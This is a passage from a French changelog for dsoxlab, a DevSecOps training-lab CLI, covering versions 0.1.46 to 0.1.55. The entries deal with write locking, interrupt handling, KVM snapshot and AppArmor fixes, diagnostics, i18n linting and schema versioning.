- **`clean` et `destroy` connaissent le fichier de recouvrement.** Un snapshot
  externe laisse un artefact dont Terraform n'a jamais entendu parler : il n'est
  dans aucun state, et le volume qu'il recouvre est supprimé sous lui. `clean`
  retire le point de reprise par `snapshot-delete`, qui refusionne le
  recouvrement et efface le fichier ; `destroy` purge tous les points de reprise
  **avant** que Terraform ne passe, parce qu'après l'`undefine` la métadonnée a
  disparu avec le domaine et le fichier devient introuvable. Même famille de
  défaut que les domaines orphelins de #107.

### Ajouté

- **`reset` donne enfin un effet observable à `snapshot_required`.** Sur un lab
  qui le déclare, `dsoxlab reset` ramène la machine à son point de reprise au
  lieu de rejouer le `cleanup.yaml`, puis rejoue le `setup.yaml`. Les labs qui
  ne le déclarent pas gardent exactement le comportement précédent.

- **Le contrat dit ce qu'un point de reprise capture, et ce qu'il ne capture
  pas.** `docs/contract-v1.fr.md`, sa version anglaise et
  `schemas/lab.schema.json` posent la frontière disque/mémoire : le retour
  arrière redémarre depuis un état disque cohérent, il ne replace pas la machine
  dans la seconde d'avant. Un lab dont l'exercice repose sur un processus en
  cours doit le relancer.
## [0.1.55] - 2026-08-21

### Ajouté

- **Un verrou d'écriture par dépôt, pour que deux terminaux cessent de s'écraser
  l'un l'autre.** Rien n'empêchait deux `dsoxlab` de travailler en même temps sur
  le même dépôt, et deux terminaux ouverts, c'est le cas normal chez un
  apprenant. L'état partagé est éparpillé : `.dsoxlab-context.json` est réécrit
  *en entier* à chaque changement, donc la seconde écriture perdait la première
  sans laisser de trace ; le state Terraform sous
  `~/.local/state/dsoxlab/<repo-id>/` ; l'inventaire et le fragment `ssh_config`
  régénérés ; les conteneurs de `runtime.services`, nommés par dépôt donc
  partagés. Seule la base SQLite de progression était protégée, par SQLite.
  `provision`, `destroy`, `run`, `check`, `submit`, `reset`, `clean` et `use`
  prennent désormais le verrou. Une seconde invocation est refusée avec le code
  de sortie **7** et un message traduit qui nomme la commande détentrice, son PID
  et depuis combien de temps elle tourne.

- **Les commandes de lecture ne sont jamais bloquées.** `list-labs`, `show`,
  `scores`, `progress`, `next`, `status`, `doctor`, `course`, `challenge`,
  `hint`, `guide`, `validate-structure` et `support` ne prennent pas le verrou :
  consulter son catalogue pendant qu'un `provision` tourne dans un autre terminal
  est un usage normal, pas un conflit.

- **Un verrou périmé n'est jamais un fichier à supprimer à la main.** Le verrou
  est un `flock` posé sur un fichier du répertoire d'état du dépôt, juste à côté
  du state Terraform qu'il protège. Le noyau le relâche quand le descripteur se
  ferme : un détenteur tué au `SIGKILL`, ou perdu dans un redémarrage, ne laisse
  rien à nettoyer, et il n'y a donc aucun verrou à « reprendre », ce qui est la
  vraie difficulté de tout verrou par fichier sentinelle. Le fichier, lui,
  survit ; il est tronqué au relâchement pour ne jamais accuser une commande
  terminée depuis longtemps, et il n'est jamais supprimé, parce que l'effacer est
  la course classique où un processus retire l'inode sous les pieds d'un autre.
  Sur un système de fichiers incapable de verrouiller (`ENOLCK`), la commande
  travaille sans filet avec un avertissement au journal, plutôt que de refuser de
  démarrer.

- **`run` rend le verrou avant d'ouvrir la session.** Un verrou tenu « pour toute
  la commande » couvrirait le sous-shell interactif, et c'est précisément là que
  l'apprenant tape `dsoxlab check`, qui serait alors refusé par sa propre
  session.

### Corrigé

- **Un Ctrl-C ne rend plus l'invite sans un mot.** Rien n'attrapait
  `KeyboardInterrupt` en dehors du pager. Typer, tout en bas, en fait un
  `Exit(130)` : le code de retour était donc déjà juste, et c'est précisément ce
  qui rendait le défaut invisible. L'apprenant retrouvait son invite sans savoir
  ce qui venait d'être interrompu, ce qui restait debout, ni quoi rejouer. Chaque
  étape longue nomme désormais ces trois choses, et sort toujours en **130**
  (`128 + SIGINT`, ce que le shell rend lui-même). Une étape mentait aussi sur le
  code, et c'est l'entrée suivante.

- **Terraform est arrêté en deux temps au lieu d'être pris de vitesse.** Il
  tourne maintenant dans sa propre session (`start_new_session`). Dans le groupe
  de processus partagé, le Ctrl-C du terminal atteignait dsoxlab et Terraform au
  même instant : impossible de savoir si le fils avait déjà reçu son signal, et
  lui en envoyer un risquait de compter pour le *second*, celui qui fait sortir
  Terraform sans finir la ressource en cours. Isolé, le fils ne reçoit que ce que
  dsoxlab lui envoie : le premier Ctrl-C lui transmet `SIGINT` et continue de
  drainer sa sortie pour qu'il puisse finir et enregistrer son état, le second
  escalade en `SIGTERM` puis `SIGKILL`. Avant, un second Ctrl-C sortait du
  `finally: proc.wait()` et laissait Terraform continuer, orphelin, à créer des
  machines que plus personne ne suivait.

- **Un playbook interrompu n'est plus rendu comme un playbook en échec.** C'est
  le seul chemin où le code de sortie lui-même était faux. `ansible-runner` pose
  ses propres handlers `SIGINT` et `SIGTERM` dès qu'on ne lui fournit pas de
  `cancel_callback`, et ne les restaure jamais. Deux conséquences, mesurées
  toutes les deux sur la version installée : pendant un playbook, un Ctrl-C ne
  levait aucun `KeyboardInterrupt`, l'exécution était annulée, et l'appelant
  rendait le `rc=254, status=canceled` obtenu en « setup.yaml a échoué » avec le
  code **2** ; et après le playbook, `SIGINT` *et* `SIGTERM` restaient détournés
  pour le reste du processus, si bien qu'un `kill` sur dsoxlab n'avait plus
  d'effet. dsoxlab fournit désormais le callback et restaure les handlers qu'il a
  trouvés.

- **Un `check` interrompu ne laisse plus pytest tourner derrière lui.** La boucle
  de lecture était abandonnée sans attendre le fils : pytest continuait de
  piloter la machine du lab pendant que l'apprenant croyait tout avoir arrêté, et
  le processus restait zombie jusqu'à la sortie de la CLI. Il est maintenant tué,
  et rien n'est enregistré, parce qu'une validation interrompue ne doit coûter
  aucun point.

- **Les autres points d'interruption sont nommés eux aussi** : le téléchargement
  du provider Terraform, l'attente SSH après un provision (l'infrastructure, elle,
  est en place, et rejouer `provision` est idempotent), les services
  conteneurisés (l'un d'eux peut être debout sans avoir été initialisé, ce que le
  prochain `run` répare en rejouant `post_start`) et la session interactive du
  lab. Un Ctrl-C ailleurs est rattrapé par un filet de dernier recours posé sur
  le groupe Click, dernier endroit capable de nommer l'interruption avant que
  typer n'en fasse une sortie 130 muette.
## [0.1.54] - 2026-08-21

### Corrigé

- **Une `section` déclarée n'est plus écrasée par le moteur.** La valeur par
  défaut de `LabDefinition.section` était `linux`, et le scanner se servait de
  cette même chaîne comme sentinelle « rien de déclaré ». Les deux étaient donc
  indiscernables : un lab qui écrivait `section: linux` dans un catalogue d'une
  autre catégorie voyait sa déclaration remplacée en silence. La sentinelle est
  désormais `None`, l'inférence du mode legacy rend `None` au lieu d'inventer
  une valeur, et plus aucun nom de domaine ne vit dans le code qui lit un
  catalogue. Aucun catalogue existant ne change de comportement — aucun des 284
  labs ne déclare `section: linux` — mais le premier auteur tiers y serait
  tombé.

- **Les couleurs de section et de niveau ne viennent plus d'une liste de
  domaines.** `reporting/console.py` associait `linux`, `ansible`, `terraform`,
  `kubernetes`, `rhcsa`… à des couleurs, ce qui est de la connaissance de
  domaine dans le moteur, avec une seule conséquence visible : les catalogues
  de cette liste étaient colorés, tous les autres uniformément blancs. La
  couleur est maintenant tirée du nom lui-même (`crc32` sur une palette fixe) :
  stable d'une exécution à l'autre, et disponible pour tout catalogue.

- **`exam_passing_score` pose enfin un seuil de réussite.** Onze labs d'examen
  en déclaraient un — les examens blancs RHCSA et LFCS, et neuf drills — avec
  un commentaire expliquant le seuil retenu, et personne ne le lisait : un
  apprenant qui rendait 40/100 sur un mock RHCSA ne lisait nulle part qu'il
  avait échoué. Le champ fait désormais partie du contrat, en **pourcentage**
  du barème du lab, et il est rendu par `dsoxlab show` avant l'examen, par
  `dsoxlab submit` sous forme de verdict reçu/recalé, et par `dsoxlab scores`
  dans une colonne Verdict. La comparaison est exacte : 69,5 % du barème échoue
  à une barre de 70 %.

- **`meta.yml` gagne le mécanisme de traduction que le reste du contrat avait
  déjà.** Les titres de section sont les noms de blocs qu'affiche `dsoxlab
  progress`, et les trois catalogues les écrivent en français : une session
  anglaise lisait donc du français. Un catalogue avait tenté `title_en:` /
  `description_en:`, que personne ne lisait. Un `meta.<langue>.yml` posé à côté
  du `meta.yml` surcharge désormais `repo.title`, `repo.description`,
  `sections[].title` et `sections[].description` — même convention par fichier
  que `lab.<langue>.yaml`, avec les sections appariées par `id` plutôt que par
  position. Le catalogue de démonstration packagé en fournit un.

### Ajouté

- **`validate-structure` signale toute clé que personne ne lit.** Le vrai
  correctif des quatre clés mortes n'est pas de solder ces quatre-là : c'est
  qu'une cinquième ne puisse plus s'installer en silence. Le contrôle relit
  `meta.yml`, `lab.yaml` et leurs fichiers de traduction depuis le disque,
  descend dans chaque bloc que le contrat décrit, et nomme chaque clé inconnue
  avec la clé la plus proche que le moteur lit vraiment. Il laisse tranquilles
  les mappings libres — `runtime.targets[].roles`, `runtime.services[].env`,
  `infra.providers.<provider>` — dont les clés appartiennent au catalogue. Les
  clés connues sont tenues contre les schémas JSON publiés par un test, pour
  que les deux ne puissent pas diverger.

  Le **parseur, lui, reste tolérant** : ignorer une clé inconnue est une
  garantie de la v1, et c'est ce qui permet à un outil v1 de survivre à un
  catalogue v1.1. Ceci est un lint, pas le parseur.

  Conséquence sur les catalogues en l'état : `linux-dsoxlab-training` signale
  `runtime.hosts_required` (un lab, redondant avec les deux targets qu'il
  déclare déjà), et `terraform-training` signale `sections[].title_en` et
  `sections[].description_en` (à déplacer dans un `meta.fr.yml`).
  `ansible-training` est propre.

## [0.1.53] - 2026-08-21

### Modifié

- **Le garde-fou i18n analyse désormais tout le paquet, plus le seul `cli.py`.**
  La règle « tout texte affiché passe par `_()` » était déjà tenue par un test,
  ce qui est la bonne façon de la tenir. Mais ce test n'analysait qu'un fichier.
  Tout ce que lèvent `infra/`, `runtimes/`, `services/` et `templates/` lui
  échappait, c'est-à-dire exactement les messages qu'un apprenant lit quand
  quelque chose casse : une session entièrement anglaise répondait `terraform est
  absent du PATH`. La règle avait un gardien qui ne regardait qu'une porte sur
  cinq.

- **Le critère est écrit dans le test, parce que c'est là qu'est la difficulté.**
  Un garde-fou trop laxiste ne garde rien ; trop strict, il se fait désactiver au
  premier faux positif. Un littéral est un texte d'interface quand deux choses
  sont vraies ensemble. Il atteint un humain, par l'un de quatre puits : `help=`
  et `description=`, les helpers `error`/`info`/`warn`/`success`, le texte d'un
  `raise` (cette CLI rend ses erreurs par `error(str(exc))`, donc le message
  d'une exception **est** de l'interface), et les verbes de sortie
  `.print()`/`.echo()`/`.secho()`. Et il s'écrit comme une phrase, définie ici
  comme au moins deux mots séparés par une espace, un fragment sans espace
  comptant pour un seul mot. Cette dernière clause est tout le réglage : elle
  laisse passer `meta.yml`, `challenge/tests`, `lab_starting` et la mise en forme
  pure telle que `f"  ✔ {fqdn} ({ip})"`, tout en attrapant ce qui est écrit pour
  être lu.

- **Deux exclusions sont décidées à voix haute, chacune tenue par son test.**
  `logger.*` n'est pas un puits d'interface : le journal est un artefact de
  diagnostic, lu à côté d'une trace Python, et le traduire rendrait deux rapports
  de bug incomparables selon la langue de qui les produit. `models/` reste hors
  périmètre parce que le bon patron y vit déjà, `UnsupportedSchemaVersion` et
  `ProviderUnresolved` portant des données pendant que la CLI compose la phrase
  traduite ; convertir à ce patron les 24 `ValueError` du contrat est une
  refonte, pas un correctif d'i18n.

### Corrigé

- **43 phrases françaises en dur ne fuient plus dans une session anglaise.**
  Elles sont la conséquence du garde-fou étendu, pas sa raison d'être : il les a
  fait apparaître d'un coup, dans `infra/credentials.py` (13), `runtimes/vm.py`
  (8), `runtimes/services.py` (5), `infra/inventory.py` (4),
  `infra/terraform.py` (4), `infra/ansible.py` (3), `runtimes/manager.py` (2),
  `templates/__init__.py` (2), `infra/snapshot/__init__.py` (1) et
  `services/lab_service.py` (1). Les 38 clés nouvelles ont été ajoutées
  simultanément dans `i18n/strings/en.py` et `i18n/strings/fr.py`, et
  `dsoxlab provision` sans terraform sur le PATH répond maintenant dans la langue
  de la session, ce qui était le symptôme à l'origine de l'issue.
## [0.1.52] - 2026-08-21

### Corrigé

- **Les disques des VM se déclarent par chemin, et AppArmor cesse de tous les
  refuser.** Le template KVM empaqueté demandait un disque déclaré par référence
  de pool (`<disk type='volume'>`), or `virt-aa-helper`, qui fabrique le profil
  AppArmor du domaine à partir de ce XML, ne sait pas résoudre cette forme en
  chemin de fichier. Aucun disque n'entrait donc dans le profil, et qemu se
  voyait tout refuser : `Could not open '…qcow2': Permission denied`, sur une
  machine où `dsoxlab doctor` venait de passer au vert. Cela ressemblait à un
  problème de propriétaire sans en être un : mettre tous les volumes en
  `libvirt-qemu:kvm` n'y changeait rien.

  Les trois disques (système, seed cloud-init et disque additionnel optionnel)
  pointent désormais le chemin absolu de leur volume. Les volumes restent créés
  dans le pool : seule la façon dont le domaine les désigne change. libvirt
  accorde alors les droits de lui-même, droit de verrouillage `k` compris, celui
  sans lequel l'échec devient `Failed to lock byte 100`.

  Rien n'est modifié sur la machine de l'apprenant, et c'est tout l'intérêt.
  Poser `security_driver = "none"` dans `/etc/libvirt/qemu.conf` fait bien
  démarrer le domaine, et éteint du même geste le confinement de toutes les VM
  de la machine : un contre-exemple enseigné, dans un outil DevSecOps, à des
  gens qui apprennent le métier. Une règle AppArmor locale aurait marché aussi,
  mais c'est une modification du système dont ce correctif n'a pas besoin.

  Mesuré sur Ubuntu 24.04.2 avec dmacvicar/libvirt 0.9.8 et le `virt-aa-helper`
  de la distribution, sur deux domaines créés côte à côte à partir du même
  volume : `type='volume'` produit un profil ne portant aucune règle de disque,
  `type='file'` produit `"/var/lib/…/x.qcow2" rwk,`. Ce qui reste à confirmer
  sur une machine réellement neuve, c'est le bout du parcours : les profils
  libvirt de la machine de développement sont en mode `complain`, où toute VM
  démarre dans les deux cas.

- **`doctor` ne confond plus un pool de stockage arrêté avec un pool absent.**
  `virsh pool-list --name` ne liste que les pools **actifs**. Un pool défini
  mais jamais démarré n'y figurait pas, le contrôle le déclarait introuvable, et
  proposait un `pool-define-as` qui échoue aussitôt sur « pool already exists ».
  Terraform, lui, sort sur un message entièrement différent (`storage pool 'x'
  is not active`), et le geste qui débloque est `pool-start`. Les deux états
  sont désormais distingués, chacun avec sa remédiation.

- **La remédiation nomme le pool que le dépôt vise réellement.** L'explication
  « Pool Not Found » affichée après un `provision` en échec codait `default` en
  dur. Un catalogue pointant son propre pool via
  `infra.providers.kvm.storage_pool` se voyait proposer la création d'un pool
  que personne n'utilise. Le nom est maintenant lu dans le message que libvirt a
  produit.

### Ajouté

- **`infra.providers.kvm.storage_pool` entre dans le contrat documenté.** Le
  réglage est lisible par le template empaqueté depuis la 0.1.42 et n'était
  décrit nulle part : un formateur dont le pool ne s'appelle pas `default`
  n'avait aucun moyen de l'apprendre autrement qu'en lisant le Terraform
  empaqueté. `docs/contract-v1.md`, sa version française et
  `schemas/meta.schema.json` le portent désormais, avec `default` pour valeur
  par défaut. Pas de montée de version du contrat : un champ optionnel muni
  d'un défaut ne casse aucun catalogue.

- **Un test lit le template et exige que le contrat en parle.** Il parcourt les
  appels `lookup(var.provider_config, …)` du `main.tf` KVM et tombe sur toute
  clé pilotable depuis `meta.yml` mais absente des trois documents, ou dont le
  défaut a dérivé. Le contrôle bidirectionnel de `tests/test_json_schemas.py` ne
  peut pas voir ces clés, qui ne passent jamais par `models/repo.py` : c'est la
  porte qui manquait.

## [0.1.51] - 2026-08-21

### Ajouté

- **Une suite de bout en bout « boîte noire », `tests_e2e/`.** Les 421 tests
  unitaires parlent tous au moteur depuis l'intérieur. Ils prouvent que les
  fonctions font ce qu'elles disent ; ils ne prouvent jamais que *le programme
  installé* se comporte comme promis. Un point d'entrée cassé, un fichier de
  données absent de la roue, un `console_scripts` mal déclaré : rien de cela
  n'était détectable par une suite verte. La nouvelle suite construit la roue,
  l'installe dans un environnement virtuel jetable et pilote le binaire
  `dsoxlab` par sous-processus, en n'assérant que sur le code de retour, la
  sortie standard, la sortie d'erreur et les fichiers laissés sur le disque.

- **Le parcours de l'inconnu est rejoué en entier :** `demo`, `list-labs`,
  `run`, `check`, `scores`, d'une machine nue jusqu'au 100/100 sur le lab de
  démonstration packagé. Il n'exige ni KVM, ni Incus, ni Docker, ni le moindre
  privilège (le catalogue de démonstration est un lab `shell`), et le job dure
  environ six secondes, construction de la roue comprise.

- **La suite peut échouer, et c'est tout son intérêt.** Le même lab vaut 100/100
  une fois résolu et 0/100 avec un code de retour non nul quand il ne l'est
  pas ; prendre son unique indice fait tomber le même travail parfait à 80/100.
  Exclure le catalogue de démonstration de la roue fait rougir les contrôles
  d'empaquetage et entraîne tout le parcours avec eux : c'est la preuve que le
  sujet du test est bien la distribution, et pas l'arborescence source.

- **La règle « aucun import de `dsoxlab` » est tenue par un test,** sur le
  modèle de `tests/test_i18n_coverage.py`. Trois portes, parce qu'une seule se
  contourne : une analyse syntaxique de chaque fichier de la suite pour
  `import dsoxlab`, une deuxième pour la voie dynamique
  (`importlib.import_module("dsoxlab")`), et une troisième qui lit `sys.modules`
  à l'exécution, qu'aucune astuce syntaxique n'esquive.

### Modifié

- **La CI gagne un job à elle, `End-to-end (black box, installed wheel)`.** Il
  est séparé de la matrice unitaire à dessein : une E2E rouge et une suite
  unitaire rouge ne disent pas la même chose, et seule la première annonce que
  l'outil empaqueté est cassé. `tests_e2e/` porte sa propre `pytest.ini`, donc
  `uv run pytest` continue de ne jouer que la suite unitaire et la porte de
  contribution garde la durée qu'on lui a mesurée.

- L'étape ruff lint désormais aussi `tests_e2e`, ce qui l'aligne sur le hook
  pre-commit, qui a toujours tourné sur tous les fichiers Python de l'arbre.

## [0.1.50] - 2026-08-20

### Modifié

- **La complétion shell ne repose plus sur `shell_complete`, que typer
  déprécie.** Les dix arguments `lab_id` (`show`, `run`, `course`, `challenge`,
  `guide`, `hint`, `check`, `submit`, `reset`, `clean`) passaient par le
  `shell_complete=` de click, un mot-clé dont typer 0.27 avertit et dont il
  annonce la suppression. Le passage à `autocompletion=` n'est pas un
  renommage : la fonction ne reçoit plus les trois positionnels
  `(ctx, param, incomplete)`, mais les paramètres que typer déduit de ses
  annotations, et elle rend désormais des couples `(valeur, aide)` au lieu des
  `CompletionItem` de click, que typer refuse. L'aide affichée à côté de chaque
  proposition, le titre du lab, est préservée : zsh affiche toujours
  `identifiant-du-lab -- Titre du lab`.

- **La suite n'émet plus un seul `DeprecationWarning` de typer,** contre 490 par
  exécution. Une dépréciation noyée dans 490 autres n'est plus un signal, et la
  prochaine, celle qui comptera vraiment, serait arrivée dans ce bruit.

### Ajouté

- **La complétion est enfin couverte par des tests qui la déclenchent
  vraiment.** Rien n'exerçait le mécanisme : la complétion pouvait cesser de
  proposer quoi que ce soit sans que ruff, mypy ni la suite ne bronchent, et la
  panne ne serait apparue que sous la forme d'un `Tab` sans effet chez
  l'apprenant. Les nouveaux tests demandent une complétion à la CLI comme le
  fait le shell, par la variable d'environnement que pose le script zsh généré,
  puis lisent ce qui revient : les propositions, le filtrage par le préfixe
  saisi, l'aide affichée, les dix commandes une par une, et les cas dégradés
  (hors d'un dépôt de labs, avec un `meta.yml` cassé, avec un contrat trop
  récent pour être lu) où le `except` aveugle doit rendre une liste vide plutôt
  qu'une trace Python dans le shell.

## [0.1.49] - 2026-08-20

### Corrigé

- **`doctor` déclarait Terraform vert sans lire son code retour.** Le contrôle
  lançait `terraform version` et ne regardait que la sortie standard : un
  binaire présent mais inutilisable — cache de plugins corrompu, wrapper cassé,
  architecture incompatible — sort en code non nul sans rien écrire sur stdout,
  et le contrôle affichait alors « ok » en se déclarant vert. `provision`
  échouait ensuite sur une machine que `doctor` venait de dire prête, ce qui est
  la pire chose qu'un diagnostic puisse faire. Le code retour est désormais lu,
  et l'échec porte la dernière ligne de l'erreur de Terraform.

- **Un bail DHCP refusé par libvirt disparaissait en silence.** `provision`
  ajoute au mieux les baux statiques manquants d'un réseau KVM existant ; un
  `virsh net-update` en échec ne journalisait rien du tout. Sans ce bail, l'hôte
  n'obtient jamais son adresse, et la panne ne ressortait que bien plus tard en
  « hôte injoignable » sans jamais nommer sa cause. Best-effort veut dire
  « on continue », pas « on se tait » : le refus est désormais journalisé en
  avertissement.

### Modifié

- **Le jeu de règles de lint est déclaré en entier dans `pyproject.toml`.** La
  configuration s'appuyait sur la sélection par défaut de ruff et se contentait
  de l'étendre avec `S`. Ruff 0.16 a élargi ce défaut : la même commande, sur le
  même code, est passée de 0 à 123 erreurs, dont aucune ne relevait de `E`, `F`
  ou `S` — un changement de périmètre que personne n'avait décidé, arrivé avec
  une montée de version. `select` remplace maintenant le défaut au lieu de
  l'étendre (`F`, `E`, `W`, `I`, `UP`, `B`, `S`, `SIM`, `ISC`, `RUF`, `PLE`,
  `PLW`, `BLE`, `DTZ`, `LOG`, `G`, `PTH`, `PYI`, `EXE`, `FURB`), et chaque
  famille écartée y est nommée avec la mesure qui le justifie.

- **Chaque `subprocess.run` dit désormais s'il contrôle son code retour.** Les
  19 appels qui omettaient `check=` ont été repris un par un : les 19 étaient
  délibérés — une sonde dont le code retour EST la réponse, une boucle
  d'attente, une cascade de réparations qui doit survivre à un échec. Ils le
  disent maintenant, par un `check=False` et un commentaire. L'un d'eux, en
  revanche, ne lisait son code retour nulle part : c'était le défaut Terraform
  ci-dessus.

- **`typer` 0.26.8 → 0.27.1, `pre-commit` 4.6.0 → 4.6.2, `ruff` → 0.16.3.**

## [0.1.48] - 2026-08-20

### Corrigé

- **`virsh` était appelé par `sudo` sans nécessité, ce qui éteignait le
  diagnostic là où il sert le plus.** La configuration que recommande libvirt
  est d'ajouter l'utilisateur au groupe `libvirt` : il joint alors l'URI système
  sans `sudo`, et sans qu'aucun `NOPASSWD` n'existe. Exiger `sudo -n` d'emblée
  faisait donc répondre « hyperviseur non interrogeable » sur une machine où
  `virsh list --all` fonctionne parfaitement, et c'est précisément la machine
  d'un apprenant qui découvre l'outil. dsoxlab détecte désormais le chemin qui
  répond, direct d'abord puis `sudo -n`, et déclare l'URI (`--connect
  qemu:///system`) au lieu de dépendre de celle que la distribution choisit :
  la vraie raison d'être de `sudo` ici était l'URI, pas le privilège.

  Le `-n` est conservé sur le repli, et il n'est pas décoratif : la sortie de
  ces commandes est capturée, donc un prompt de mot de passe n'aurait aucun
  terminal où s'afficher et l'appel resterait pendu jusqu'au délai maximal.

  Le backend de snapshot emprunte maintenant la même porte. Ses quatre appels
  codaient `sudo virsh` en dur **sans** `-n` : ce sont eux qui pendaient.

- **Les lignes par hôte de `status` affichaient deux marqueurs**, `✘   ✘
  hote.lab`, parce que `error()` pose déjà le sien. Ce qui se lit comme un
  défaut de rendu dans la sortie qu'on montre à un apprenant.


- **Un `provision` échoué laissait des machines derrière lui, et `destroy`
  sortait en succès sans les voir.** Quand `libvirt_domain` échoue au démarrage,
  le provider a déjà *défini* le domaine mais ne l'inscrit jamais au state
  Terraform. `terraform destroy` n'avait donc rien à supprimer : la commande
  affichait `✔ Infrastructure détruite.` et sortait en 0 alors que les machines
  étaient toujours debout, et tout `apply` suivant mourait sur `domain already
  exists`. Sur une Ubuntu neuve, où le premier provisionnement échoue pour
  d'autres raisons, aucune commande `dsoxlab` n'en sortait, et la procédure de
  récupération documentée par les catalogues est justement `destroy` puis
  `provision`.

  `provision` regarde désormais l'hyperviseur avant de démarrer : les machines
  déclarées dans le `meta.yml` qui y existent sans être au state sont nommées,
  avec la commande `virsh undefine` exacte qui les retire, et la commande sort
  en 5 au lieu de perdre une minute dans un `apply` qui ne peut pas aboutir.
  `destroy` regarde à nouveau une fois Terraform terminé, et retire ce qu'il a
  laissé, après une confirmation explicite : rien ne prouve à `dsoxlab` qu'un
  domaine homonyme soit bien le sien. `--yes` vaut confirmation. Une
  confirmation refusée, ou un retrait qui échoue, sort en 6 et nomme la commande
  manuelle : une machine encore debout ne doit jamais être annoncée détruite.

  Seuls les `infra.hosts[].name` du dépôt courant sont considérés : une machine
  que ce catalogue ne déclare pas n'est jamais nommée, ni retirée. Un
  `provision` réussi suivi d'un `destroy` se comporte exactement comme avant,
  sans un avertissement de plus. (#107)

- **`status` ne demandait jamais son état à libvirt : deux devinettes au lieu
  d'un diagnostic.** La commande capturait la vraie raison de chaque échec SSH,
  hôte par hôte, puis la jetait pour afficher une phrase qui proposait deux
  causes à la fois (« cloud-init tourne peut-être encore, ou alors
  reprovisionne »). Les deux étaient fausses dans le cas observé : trois hôtes,
  un seul qui répond, deux en `No route to host`. Or `EHOSTUNREACH` et
  `ECONNREFUSED` disent des choses **opposées** sur l'état d'une machine, et
  l'outil les traitait pareil.

  Sur un provider dont l'état des machines est interrogeable, `status` demande
  maintenant cet état et nomme une cause, et un geste, par hôte : un domaine
  inexistant renvoie vers `dsoxlab provision` ; un domaine arrêté renvoie vers
  `virsh start` et cite l'état que libvirt rapporte ; un domaine en marche sans
  bail DHCP renvoie vers `virsh console` ; un domaine en marche qui détient son
  adresse renvoie vers cloud-init et vers l'attente. Là où l'hyperviseur ne peut
  pas être interrogé, la couche SSH distingue déjà « personne ne répond à cette
  adresse » de « quelque chose répond et refuse le port ».

  L'interrogation est paresseuse, rien n'est demandé tant que tous les hôtes
  répondent, et elle n'est jamais fatale. Un provider sans état interrogeable,
  un `virsh` absent, un `sudo` refusé ou un démon éteint retombent sur le
  comportement d'avant **et le disent**, parce que transformer « je n'ai pas pu
  regarder » en « rien n'existe » serait un faux diagnostic. La sortie `--json`
  porte `domain`, `domain_state` et `cause` par hôte, plus un bloc `hypervisor`
  qui distingue une réponse vide d'une absence de réponse. (#122)

### Modifié

- **`virsh` est invoqué en `sudo -n virsh`.** La sortie de ces commandes est
  capturée, donc un prompt de mot de passe n'avait aucun terminal où s'afficher
  et l'appel restait pendu jusqu'au timeout. Avec `-n`, `sudo` refuse
  immédiatement et l'appelant peut le dire. Le backend de snapshot KVM, qui
  utilisait la forme interactive, en bénéficie aussi.

- **`status` joue ses sondes SSH sous `LC_ALL=C`.** La raison de l'échec vient
  de `strerror`, que la bibliothèque C traduit : sans ce verrou, `No route to
  host` s'écrit différemment sur chaque poste et aucun diagnostic ne pourrait le
  reconnaître.

- `incus` et `outscale` sont explicitement hors périmètre de l'interrogation de
  l'hyperviseur, et le code écrit pourquoi : le template incus crée des
  ressources `incus_instance`, que le démon incus gère et que `virsh` ne voit
  pas, et Outscale est un cloud distant sans hyperviseur local. Les deux gardent
  leur comportement d'avant, énoncé plutôt que tacite.

## [0.1.47] - 2026-08-20

### Corrigé

- **Le snapshot KVM visait un domaine qui n'existe pas.** Le template Terraform
  packagé ici nomme chaque domaine libvirt avec le `infra.hosts[].name` du
  `meta.yml`, tel quel, donc un FQDN : `control-node.lab`. Le backend de
  snapshot supposait la convention inverse et coupait le FQDN au premier point,
  si bien que `create`, `revert`, `delete` et `list_` visaient tous
  `control-node`, que libvirt ne connaît pas. Vérifié sur un hyperviseur réel :
  `virsh domstate control-node` répond `failed to get domain`, `virsh domstate
  control-node.lab` répond `running`.

  Le nom du domaine est désormais **résolu contre libvirt** au lieu d'être
  reconstruit de tête : le FQDN d'abord, ce que produit le template, puis le
  nom court en repli pour les infrastructures créées par une version antérieure
  du template. Renommer les domaines côté Terraform aurait recréé toutes les VM
  de tous les catalogues pour un bénéfice nul.

  Un hôte qui ne correspond à aucun domaine lève maintenant une erreur qui
  nomme l'hôte, les noms essayés et les domaines qui existent, au lieu de
  laisser remonter le laconique `error: failed to get domain` de `virsh`.
  `delete` reste tolérant et se contente de journaliser, pour qu'un nettoyage
  n'échoue jamais sur ce qui a déjà disparu.

  Rien n'activait ce chemin : aucun lab d'aucun catalogue ne pose
  `snapshot_required: true`, et le module n'avait aucun test. C'est ainsi que
  les deux conventions ont divergé sans bruit. La docstring du module, qui
  énonçait la convention inverse et a autorisé la divergence, est corrigée, et
  la résolution est désormais couverte par des tests.
## [0.1.46] - 2026-08-20

### Ajouté

- **Le contrat d'entrée est versionné : `schema_version` dans `meta.yml` et
  `lab.yaml`.** Ces deux fichiers sont l'interface publique du moteur, et cette
  interface n'avait jusqu'ici aucun numéro. Un champ qui change de sens ne
  pouvait donc être ni annoncé, ni détecté, ni refusé : il se manifestait par un
  lab qui disparaît du catalogue, sans un mot. C'est le symptôme le plus coûteux
  à diagnostiquer de tout le projet.

  L'absence du champ vaut la **version 1** : aucun des 284 labs des trois
  catalogues existants n'a quoi que ce soit à changer, puisque pas un seul ne le
  déclare aujourd'hui. Un fichier qui annonce une version que ce dsoxlab ne lit
  pas est désormais nommé, et nommé différemment selon le fichier. Un `meta.yml`
  venu du futur **arrête la commande** : il décrit tout le catalogue, le lire de
  travers rendrait tout le reste douteux. Un `lab.yaml` isolé venu du futur est
  **écarté avec un avertissement**, le reste du catalogue continuant d'être
  servi : sans cela, personne ne pourrait jamais publier le premier lab v2 sans
  casser le catalogue de tous les apprenants pas encore à jour.

  La lecture est stricte là où le reste du contrat est tolérant : `"1"`, `1.0` et
  `true` sont refusés plutôt qu'arrondis. Un numéro de version n'est pas une
  mesure, et transformer `1.5` en `1` sans un mot est exactement le silence que
  ce champ existe pour supprimer.

  À ne pas confondre avec la version de la sortie JSON (`reporting/machine.py :
  SCHEMA`), qui versionne ce que dsoxlab **écrit** pour d'autres programmes. Deux
  contrats, deux publics, deux rythmes. On ne les incrémente jamais ensemble.

- **`dsoxlab validate-structure` voit maintenant des fichiers qu'aucun autre
  contrôle ne peut voir.** Il lit `schema_version` directement sur le disque,
  avant la découverte. Tous les autres validators itèrent sur des labs déjà
  chargés : un fichier que le parseur rejette a toujours traversé la validation
  sans un mot. Celui-ci le rapporte, nomme le fichier et donne la valeur.

- **`schemas/lab.schema.json` et `schemas/meta.schema.json`, publiés pour les
  éditeurs et pour la CI.** Une ligne `# yaml-language-server: $schema=…` en tête
  de fichier suffit pour que tout éditeur faisant tourner `yaml-language-server`
